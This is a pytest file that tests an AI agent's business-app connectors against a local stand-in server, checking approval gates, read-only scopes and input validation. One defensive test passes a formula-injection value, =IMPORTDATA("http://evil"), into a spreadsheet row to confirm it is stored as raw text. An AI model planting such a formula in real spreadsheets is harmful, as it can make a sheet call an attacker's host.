"""Business tools write only what was approved. A local HTTP server stands in for the providers."""

from __future__ import annotations

import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, unquote, urlparse

import pytest

from app.tenants import tenant_workspace
from uap.action_policy import ActionPolicy
from uap.agent_tools import openai_tools_schema
from uap.universal_connect.credentials import connect_credentials
from uap.universal_connect.manifests import CONNECTORS
from uap.universal_connect.runtime import TOOL_ACTIONS, TOOL_SPECS, WRITE_ACTIONS, execute_action, missing_write_access
from uap.universal_connect.vault import ConnectVault

SHEETS = "https://www.googleapis.com/auth/spreadsheets"
DRIVE_FILE = "https://www.googleapis.com/auth/drive.file"

REPLIES = {
    ("GET", "/api/v2/user"): {"user": {"id": 7, "username": "Lan"}},
    ("GET", "/api/v2/team"): {"teams": [{"id": "t1"}]},
    ("GET", "/api/v2/team/t1/space"): {"spaces": [{"id": "s1", "name": "Vận hành"}]},
    ("GET", "/api/v2/space/s1/list"): {"lists": [{"id": "l1", "name": "Việc tuần"}]},
    ("GET", "/api/v2/space/s1/folder"): {"folders": [{"name": "Dự án", "lists": [{"id": "l2", "name": "Web"}]}]},
    ("GET", "/api/v2/team/t1/task"): {"tasks": [{"id": "k1", "name": "Gọi khách", "status": {"status": "open"}, "list": {"name": "Việc tuần"}}]},
    ("POST", "/api/v2/list/l1/task"): {"id": "k2", "url": "https://app.clickup.com/t/k2"},
    ("GET", "/v1/users/me"): {"success": True, "data": {"id": 3, "email": "sales@example.com"}},
    ("GET", "/api/v2/deals"): {"success": True, "data": [{"id": 5, "title": "Hợp đồng A", "value": 10, "secret": "x"}]},
    ("POST", "/api/v2/persons"): {"success": True, "data": {"id": 11}},
    ("POST", "/api/v2/deals"): {"success": True, "data": {"id": 12}},
    ("GET", "/v0/meta/whoami"): {"id": "usr1"},
    ("GET", "/v0/meta/bases"): {"bases": [{"id": "app1", "name": "Kho"}]},
    ("POST", "/v0/app1/Đơn hàng"): {"records": [{"id": "rec1"}]},
    ("POST", "/v1/pages"): {"id": "p2", "url": "https://notion.so/p2"},
    ("PATCH", "/v1/blocks/p1/children"): {"results": []},
    ("POST", "/v1/search"): {
        "results": [
            {"id": "p1", "object": "page", "properties": {"Tên": {"type": "title", "title": [{"plain_text": "Kế hoạch"}]}}},
            {"id": "d1", "object": "database", "title": [{"plain_text": "Khách hàng"}]},
        ]
    },
    ("GET", "/1/members/me"): {"id": "u1", "fullName": "Lan"},
    ("POST", "/1/cards"): {"id": "c1", "shortUrl": "https://trello.com/c/c1"},
    ("GET", "/api/1.0/workspaces"): {"data": [{"gid": "w1", "name": "Công ty"}]},
    ("GET", "/api/1.0/projects"): {"data": [{"gid": "a1", "name": "Ra mắt"}]},
    ("POST", "/api/1.0/tasks"): {"data": {"gid": "a2", "permalink_url": "https://app.asana.com/a2"}},
    ("POST", "/crm/v3/objects/contacts"): {"id": "h1"},
    ("PATCH", "/crm/v3/objects/contacts/h1"): {"id": "h1"},
    ("POST", "/v4/spreadsheets/b1/values/Tháng 12!A1:append"): {"updates": {"updatedRange": "'Tháng 12'!A5:C5", "updatedRows": 1}},
    ("PUT", "/v4/spreadsheets/b1/values/Tháng 12!B2"): {"updatedRange": "B2", "updatedCells": 1},
    ("GET", "/v4/spreadsheets/b1/values/Tháng 12!A1:B2"): {"values": [["a", "b"]]},
    ("POST", "/upload/drive/v3/files"): {"id": "f1", "name": "Báo cáo", "webViewLink": "https://docs.google.com/f1"},
}


@pytest.fixture()
def provider(monkeypatch):
    calls: list[dict] = []

    class StandIn(BaseHTTPRequestHandler):
        def log_message(self, *_args) -> None:
            return

        def _answer(self) -> None:
            parsed = urlparse(self.path)
            raw = self.rfile.read(int(self.headers.get("Content-Length") or 0)).decode("utf-8")
            calls.append({
                "method": self.command, "path": unquote(parsed.path), "query": parse_qs(parsed.query), "raw": raw,
                "body": json.loads(raw) if raw.startswith("{") else None, "headers": dict(self.headers),
            })
            reply = REPLIES.get((self.command, unquote(parsed.path)))
            data = json.dumps(reply if reply is not None else {"error": "missing"}).encode()
            self.send_response(200 if reply is not None else 404)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        do_GET = do_POST = do_PUT = do_PATCH = _answer  # noqa: N815

    server = ThreadingHTTPServer(("127.0.0.1", 0), StandIn)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    origin = f"http://127.0.0.1:{server.server_address[1]}"
    monkeypatch.setenv("NARNA_CONNECT_HTTP_ORIGIN", origin)
    monkeypatch.setenv("NARNA_CONNECT_GOOGLE_ORIGIN", origin)
    yield calls
    server.shutdown()


def _save(workspace, connector_id, scopes, access="read_write"):
    ConnectVault(workspace).save(
        connector_id, access_token="tok", refresh_token="", expires_at="", scopes=scopes, access=access,
        account_id="1", account_label="Lan",
    )


def _run(workspace, action, args):
    return execute_action(workspace, action, args, approved=True)


def test_every_write_tool_asks_first(tmp_path):
    policy = ActionPolicy(tmp_path)
    for tool, action in TOOL_ACTIONS.items():
        assert (policy.level_for(tool) >= 3) == (action in WRITE_ACTIONS), tool


def test_the_model_sees_which_fields_it_may_leave_out():
    tools = {row["function"]["name"]: row["function"]["parameters"] for row in openai_tools_schema(TOOL_SPECS)}
    assert tools["hubspot_update"]["required"] == ["contact_id"]
    assert tools["trello_create"]["required"] == ["list_id", "name"]
    assert tools["sheets_append"]["properties"]["rows"]["items"]["type"] == "array"
    assert tools["airtable_create"]["properties"]["records"]["items"]["properties"]["fields"]["type"] == "array"


def test_sheets_keep_phone_numbers_and_never_plant_a_formula(owner, provider):
    workspace = tenant_workspace(owner["org_id"])
    _save(workspace, "sheets", [f"{SHEETS}.readonly", SHEETS])
    row = ["0912345678", "150000", "=IMPORTDATA(\"http://evil\")"]
    done = _run(workspace, "sheets.append", {"spreadsheet_id": "b1", "range": "Tháng 12!A1", "rows": [row]})
    assert done["ok"] is True and done["rowsAdded"] == 1
    assert provider[-1]["query"]["valueInputOption"] == ["RAW"]
    assert provider[-1]["body"]["values"] == [["0912345678", 150000, "=IMPORTDATA(\"http://evil\")"]]
    assert _run(workspace, "sheets.update", {"spreadsheet_id": "b1", "range": "Tháng 12!B2", "rows": [["1.5"]]})["ok"] is True
    assert provider[-1]["body"]["values"] == [[1.5]]
    assert _run(workspace, "sheets.append", {"spreadsheet_id": "b1", "rows": []})["code"] == "invalid_argument"
    assert _run(workspace, "sheets.read", {"spreadsheet_id": "b1", "range": "Tháng 12!A1:B2"})["ok"] is True


def test_drive_creates_a_google_doc(owner, provider):
    workspace = tenant_workspace(owner["org_id"])
    _save(workspace, "drive", ["https://www.googleapis.com/auth/drive.readonly", DRIVE_FILE])
    done = _run(workspace, "drive.create", {"name": "Báo cáo", "text": "Doanh thu tăng", "google_doc": True})
    assert done["webViewLink"] == "https://docs.google.com/f1"
    assert provider[-1]["headers"]["Content-Type"].startswith("multipart/related; boundary=")
    assert "application/vnd.google-apps.document" in provider[-1]["raw"] and "Doanh thu tăng" in provider[-1]["raw"]


def test_an_account_connected_for_reading_cannot_write(owner, provider):
    workspace = tenant_workspace(owner["org_id"])
    _save(workspace, "asana", ["default"], access="read")
    assert _run(workspace, "asana.projects", {})["projects"][0]["name"] == "Ra mắt"
    before = len(provider)
    assert _run(workspace, "asana.create", {"project_id": "a1", "name": "Gọi khách"})["code"] == "insufficient_scope"
    assert len(provider) == before
    assert missing_write_access(workspace, "asana_create") == "asana"
    assert missing_write_access(workspace, "asana_tasks") == ""
    _save(workspace, "asana", ["default"])
    assert missing_write_access(workspace, "asana_create") == ""
    assert _run(workspace, "asana.create", {"project_id": "a1", "name": "Gọi khách", "due_on": "2026-12-31"})["taskId"] == "a2"
    assert provider[-1]["body"]["data"]["due_on"] == "2026-12-31"
    assert _run(workspace, "asana.create", {"project_id": "a1", "name": "x", "due_on": "mai"})["code"] == "invalid_argument"


def test_notion_pages(owner, provider):
    workspace = tenant_workspace(owner["org_id"])
    _save(workspace, "notion", ["read", "write"])
    assert [row["title"] for row in _run(workspace, "notion.search", {"query": "k"})["results"]] == ["Kế hoạch", "Khách hàng"]
    done = _run(workspace, "notion.create", {"parent_id": "p1", "title": "Họp", "text": "Dòng 1\n\n" + "a" * 4000})
    assert done["pageId"] == "p2"
    body = provider[-1]["body"]
    assert body["parent"] == {"page_id": "p1"} and len(body["children"]) == 4
    assert _run(workspace, "notion.append", {"page_id": "p1", "text": "Thêm"})["paragraphsAdded"] == 1


def test_token_apps_connect_and_write(owner, provider):
    workspace = tenant_workspace(owner["org_id"])
    for connector_id in ("clickup", "pipedrive", "airtable"):
        assert connect_credentials(workspace, connector_id, {"token": "tok"})["ok"] is True

    assert provider[0]["headers"]["Authorization"] == "tok"
    assert [row["id"] for row in _run(workspace, "clickup.lists", {})["lists"]] == ["l1", "l2"]
    assert _run(workspace, "clickup.tasks", {})["tasks"][0]["name"] == "Gọi khách"
    assert _run(workspace, "clickup.create", {"list_id": "l1", "name": "Báo giá", "due_on": "2026-12-31"})["taskId"] == "k2"
    assert _run(workspace, "clickup.create", {"list_id": "l1", "name": "x", "due_on": "2026-02-31"})["code"] == "invalid_argument"

    deals = _run(workspace, "pipedrive.deals", {})["deals"]
    assert deals[0]["title"] == "Hợp đồng A" and "secret" not in deals[0]
    assert _run(workspace, "pipedrive.create_contact", {"name": "An", "phone": "0912"})["id"] == 11
    assert provider[-1]["body"]["phones"] == [{"value": "0912", "primary": True}]
    assert _run(workspace, "pipedrive.create_deal", {"title": "B", "value": "5000000", "currency": "vnd"})["id"] == 12
    assert provider[-1]["body"] == {"title": "B", "value": 5000000.0, "currency": "VND"}

    assert _run(workspace, "airtable.tables", {})["bases"][0]["id"] == "app1"
    records = [{"fields": [{"name": "Tên", "value": "Trà"}, {"name": "SL", "value": "12"}]}]
    assert _run(workspace, "airtable.create", {"base_id": "app1", "table": "Đơn hàng", "records": records})["recordsAdded"] == 1
    assert provider[-1]["body"]["records"] == [{"fields": {"Tên": "Trà", "SL": "12"}}]


def test_trello_and_hubspot(owner, provider):
    workspace = tenant_workspace(owner["org_id"])
    ConnectVault(workspace).save(
        "trello", access_token="tok", refresh_token="key", expires_at="", scopes=["trello.read"], access="read",
        account_id="1", account_label="Lan",
    )
    # An account connected before writing existed has to connect again.
    assert _run(workspace, "trello.create", {"list_id": "x", "name": "Thẻ"})["code"] == "insufficient_scope"
    _save(workspace, "trello", ["trello.read", "trello.write"])
    assert _run(workspace, "trello.create", {"list_id": "x", "name": "Thẻ"})["url"].endswith("/c1")
    _save(workspace, "hubspot", CONNECTORS["hubspot"]["readScopes"] + CONNECTORS["hubspot"]["writeScopes"])
    assert _run(workspace, "hubspot.create", {"company": "A"})["code"] == "invalid_argument"
    assert _run(workspace, "hubspot.create", {"phone": "0912", "first_name": "An"})["contactId"] == "h1"
    assert provider[-1]["body"]["properties"] == {"phone": "0912", "firstname": "An"}
    assert _run(workspace, "hubspot.update", {"contact_id": "h1", "company": "B"})["ok"] is True
